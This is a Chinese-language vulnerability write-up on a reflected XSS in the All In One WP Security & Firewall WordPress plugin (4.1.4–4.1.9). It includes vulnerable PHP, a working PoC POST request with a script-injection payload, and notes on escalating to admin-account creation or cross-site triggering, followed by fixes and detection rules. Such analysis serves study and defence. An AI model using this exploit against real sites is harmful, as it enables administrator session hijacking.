---
id: web-generic-xss-wordpress-aiowps-dashboard-render-tab3-request-reflected-xss
title: WordPress All In One WP Security & Firewall 4.1.4–4.1.9 后台反射型 XSS：get_current_tab() 用 sanitize_text_field($_GET[tab]) 做 handler 路由，render_tab3() 把未过滤的 $_REQUEST[tab] 拼进 hidden input 的 value；GET tab=tab3 选中 render_tab3、POST 同名 tab（request_order=GP 下覆盖 $_REQUEST）注入 "><script> 属性逃逸
type: scenario
domain: web
path: web/generic/xss
technique: wordpress-aiowps-render-tab3-request-tab-reflected-xss
tags:
- web
- xss
- reflected-xss
- wordpress
- plugin
- php
- superglobal
- request-order
- sanitize-text-field
- admin
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
affected_versions: 4.1.4 - 4.1.9（4.2.0 修复）
verification:
  verified_by: verifier-V1407
  verified_at: '2026-12-20T05:48:06+08:00'
  notes: '已对照原文与图03-13逐张核对：图04/11 的 AIOWPSecurity_Dashboard_Menu 代码（menu_tabs_handler、render_menu_page 第20行 get_current_tab、第22行 call_user_func、第30行 echo $_REQUEST["tab"]）、图05 get_current_tab 的 sanitize_text_field($_GET[tab])、图06 formatting.php:4697/4749/1072 调用链、图08 admin.php do_action、图09 plugin.php/class-wp-hook.php 调用链、图10 handle_dashboard_menu_rendering 与 new AIOWPSecurity_Dashboard_Menu、图12 Xdebug 堆栈全部行号、图07 POST 抓包（Content-Length 31、Chrome/69 UA、tab="><script>alert(1)</script>）、图13 request_order=GP、图03 的 4.2.0 changelog『Fixed a few potential XSS vulnerabilities.』均一致；affected_versions 4.1.4-4.1.9（4.2.0 修复）为原文明确；PoC 请求标注改为『按原文抓包截图整理』并注明原图 Host=localhost、Referer=http://localhost/demo.php、Connection: close；未实测。'
url: /docs/web/generic/xss/web-generic-xss-wordpress-aiowps-dashboard-render-tab3-request-reflected-xss/
draft: false
kb_aliases:
- All In One WP Security & Firewall XSS
- All In One WP Security 反射型 XSS
- AIOWPS dashboard tab XSS
- aiowpsec tab 参数 XSS
- render_tab3 $_REQUEST 回显
- WordPress 后台反射型 XSS
- request_order POST 覆盖 GET XSS
---

## 一句话结论

WordPress 插件 All In One WP Security & Firewall 4.1.4–4.1.9 的 `admin/wp-security-dashboard-menu.php` 里，`render_menu_page()` 用 `get_current_tab()` 取经 `sanitize_text_field($_GET['tab'])` 过滤的 `$tab` 去选 `$menu_tabs_handler` 并 `call_user_func` 到 `render_tabN()`；但 `render_tab3()` 输出页签 hidden input 时却直接拼接未过滤的 `$_REQUEST["tab"]`。利用 php.ini `request_order = "GP"`（POST 同名值覆盖 GET 进入 `$_REQUEST`）：GET `?tab=tab3` 让路由进 `render_tab3`，POST 同名 `tab='"><script>...'` 覆盖 `$_REQUEST['tab']` 后原样 echo，`"` 闭合 `value` 属性实现后台反射型 XSS。

## 原理

- **路由侧（用了过滤后的 $_GET）**：`render_menu_page()` 先 `$tab = $this->get_current_tab();`，再 `call_user_func(array(&$this, $this->menu_tabs_handler[$tab]));`。`get_current_tab()` 为
  `$tab = isset($_GET['tab']) ? sanitize_text_field($_GET['tab']) : $tab_keys[0];`
  过滤调用链为 `sanitize_text_field()`（wp-includes/formatting.php:4697）→ `_sanitize_text_fields()`（:4749）→ `wp_check_invalid_utf8()`（:1072）。`$menu_tabs_handler` 为 `array('tab1'=>'render_tab1', ..., 'tab3'=>'render_tab3', ..., 'tab5'=>'render_tab5')`，所以 GET `tab=tab3` 才能把控制流带进 `render_tab3()`。
- **输出侧（用了未过滤的 $_REQUEST）**：`render_tab3()` 内有
  `if (isset($_REQUEST["tab"])) { echo '<input type="hidden" name="tab" value="' . $_REQUEST["tab"] . '" />'; }`
  直接 echo 未转义的 `$_REQUEST["tab"]`，既没有用过滤后的 `$tab`，也没有 `esc_attr()`/`htmlentities()`。
- **$_REQUEST 是独立副本，过滤它要过滤的来源才有用**：`sanitize_text_field($_GET['tab'])` 的结果只赋给局部变量 `$tab`，并不会回写 `$_GET`/`$_REQUEST`；`$_REQUEST` 是 `$_GET/$_POST/$_COOKIE` 的独立合并数组，因此 `$_REQUEST["tab"]` 仍是原始字符串。
- **为什么要 GET+POST 同时给**：只用 GET `tab='"><script>...'` 时，同一字符串既被 `sanitize_text_field()` 清洗后拿去索引 `$menu_tabs_handler`（含标签的 payload 清洗后不匹配任何键，`call_user_func` 走不到 `render_tab3`），也用不上了。改用 php.ini `request_order = "GP"`（默认发行版值，报文未含 'C'）：按从左到右注册、后值覆盖前值，GET 先并入 `$_REQUEST`、POST 后并入覆盖，于是 **GET `tab=tab3` 负责路由**、**POST 同名 `tab` 负责携带原始 payload 成为 `$_REQUEST['tab']`**——`$_REQUEST["tab"]` 最终取到的是 `$_POST["tab"]` 的值。
- **入口与钩子链**：`wp-admin/admin.php?page=aiowpsec` 经 `get_plugin_page_hook()` 得到 `$page_hook = 'toplevel_page_aiowpsec'`，`do_action($page_hook)` → `WP_Hook->do_action()` → `WP_Hook->apply_filters()` → `AIOWPSecurity_Admin_Init->handle_dashboard_menu_rendering()`（`include_once('wp-security-dashboard-menu.php'); new AIOWPSecurity_Dashboard_Menu();`）→ `AIOWPSecurity_Dashboard_Menu->__construct()` → `render_menu_page()` → `render_tab3()`。
- **修复**：4.2.0 版 changelog 写明 “Fixed a few potential XSS vulnerabilities.”——输出应改用过滤后的 `$tab` 并用 `htmlentities()`/`esc_attr()` 做 HTML 实体编码（原文建议）。

## 触发条件

- 目标 WordPress 安装并启用 All In One WP Security & Firewall 4.1.4–4.1.9（4.2.0 已修复）；
- 受害者为已登录的 WordPress 管理员：`wp-admin/admin.php?page=aiowpsec` 是后台菜单页，只有管理员会话能渲染该钩子页；
- php.ini 的 `request_order` 含 POST 且在 GET 之后覆盖（默认 `GP` 即可）；
- 管理员浏览器向 `/wp-admin/admin.php?page=aiowpsec&tab=tab3` 发送 POST 字段 `tab=...payload...`（`application/x-www-form-urlencoded`，可置于第三方页面的自动提交表单中随管理员会话触发）。

## 利用步骤

1. 确认站点启用 AIOWPS 且插件版本在 4.1.4–4.1.9（插件列表/更新日志；4.2.0 的 changelog 为 “Fixed a few potential XSS vulnerabilities.”）。
2. 构造请求：URL `/wp-admin/admin.php?page=aiowpsec&tab=tab3`（GET `tab=tab3` 选中 `render_tab3`），POST 体 `tab="><script>alert(1)</script>`（含 `"` 与 `<iframe src=... onload=...>` 等变体），方法 POST，`Content-Type: application/x-www-form-urlencoded`。
3. 已登录管理员会话发出该请求（原文用抓包工具直接 POST 验证，响应页面把 payload 回显进 hidden input 的 `value="..."`，弹窗 `alert(1)`）。
4. 将 payload 换成以管理员身份操作的脚本（改插件设置、建管理员账号等）即可进一步利用；也可用自动提交的表单从站外触发（同源 Cookie 由浏览器自动携带）。

## PoC

漏洞代码（简化）：

```php
// wp-content/plugins/all-in-one-wp-security-and-firewall/admin/wp-security-dashboard-menu.php
class AIOWPSecurity_Dashboard_Menu extends AIOWPSecurity_Admin_Menu {
    var $menu_tabs_handler = array(
        'tab1' => 'render_tab1', 'tab2' => 'render_tab2',
        'tab3' => 'render_tab3', 'tab4' => 'render_tab4', 'tab5' => 'render_tab5',
    );
    function render_menu_page() {
        ...
        $this->set_menu_tabs();
        $tab = $this->get_current_tab();                                // 过滤后的 $_GET['tab']
        $this->render_menu_tabs();
        call_user_func(array(&$this, $this->menu_tabs_handler[$tab]));  // 路由到 render_tab3
    }
    function render_tab3() {
        ...
        if (isset($_REQUEST["tab"])) {
            echo '<input type="hidden" name="tab" value="' . $_REQUEST["tab"] . '" />';  // 未转义
        }
    }
}
function get_current_tab() {
    $tab_keys = array_keys($this->menu_tabs);
    $tab = isset($_GET['tab']) ? sanitize_text_field($_GET['tab']) : $tab_keys[0];
    return $tab;
}
```

请求（按原文抓包截图整理，Host/Origin/Cookie 以占位符表示；原图 Host 为 localhost、Referer 为 http://localhost/demo.php、Connection: close，Content-Length 31）：

```http
POST /wp-admin/admin.php?page=aiowpsec&tab=tab3 HTTP/1.1
Host: target
Content-Length: 31
Cache-Control: max-age=0
Origin: http://target
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/69.0.3497.100 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8
Referer: http://target/wp-admin/admin.php?page=aiowpsec&tab=tab3
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: wordpress_<hash>=admin%7C...; wordpress_logged_in_<hash>=admin%7C...; wp-settings-1=...

tab="><script>alert(1)</script>
```

调用栈（原文 Xdebug 堆栈）：

```text
admin.php:224, {main}()plugin.php:453, do_action()
class-wp-hook.php:310, WP_Hook->do_action()
class-wp-hook.php:286, WP_Hook->apply_filters()
wp-security-admin-init.php:241, AIOWPSecurity_Admin_Init->handle_dashboard_menu_rendering()
wp-security-dashboard-menu.php:19, AIOWPSecurity_Dashboard_Menu->__construct()
wp-security-dashboard-menu.php:69, AIOWPSecurity_Dashboard_Menu->render_menu_page()
wp-security-dashboard-menu.php:718, AIOWPSecurity_Dashboard_Menu->render_tab3()
```

## 变体与关联

- 同源根因（只过滤/清洗一个来源、使用另一个未过滤副本）：[[web-php-rce-request-superglobal-newline-ftp-injection]]（`intval($_GET/$_POST/$_COOKIE)` 却用 `$_REQUEST` 的换行注入）；[[web-php-request-order-post-shadow-request-filter-get-bypass]]（`request_order=GP` 下 POST 同名覆盖 `$_REQUEST` 的遮蔽）。
- 其它 WordPress 插件后台 XSS：[[web-generic-xss-wordpress-idx-broker-recaptcha-update-option-stored-xss]]（存储型）、[[web-generic-xss-wp-statistics-forwarded-ip-stored-admin]]（存储型）。
- 变体：`request_order = "GPC"` 时也可用 Cookie 同名覆盖 `$_REQUEST`；`render_tab1/2/4/5` 若同样 echo `$_REQUEST` 则同一 payload 通用；GET-only 场景若路由常量能容忍清洗后的 payload 形态（如清洗只去标签），则可能省去 POST。
- 边界：`sanitize_text_field` 属“输入清洗”而非“输出转义”，它不负责 HTML 属性上下文编码，这正是本漏洞的教训——输出属性必须 `esc_attr()`。

## 检测与防御

- 修复：升级到 4.2.0+；输出回显改用过滤后的 `$tab` 并 `htmlentities($tab, ENT_QUOTES)` 或 `esc_attr()`；比较用 `===`。
- 审计/检测特征：插件代码中对同一参数 `$_GET['x']` 过滤后赋给局部变量做路由/判断，另一处却 `echo $_REQUEST['x']` 拼进 HTML 属性；WAF/日志中 POST 到 `/wp-admin/admin.php` 且参数 `tab` 含 `"`、`<script`、`onload=` 等。
- 防御：WordPress 后台页面输出统一经 `esc_attr()`/`esc_html()`；禁用 `$_REQUEST`；WAF 对 query 与 body 同名参数（尤其 `tab`）告警。
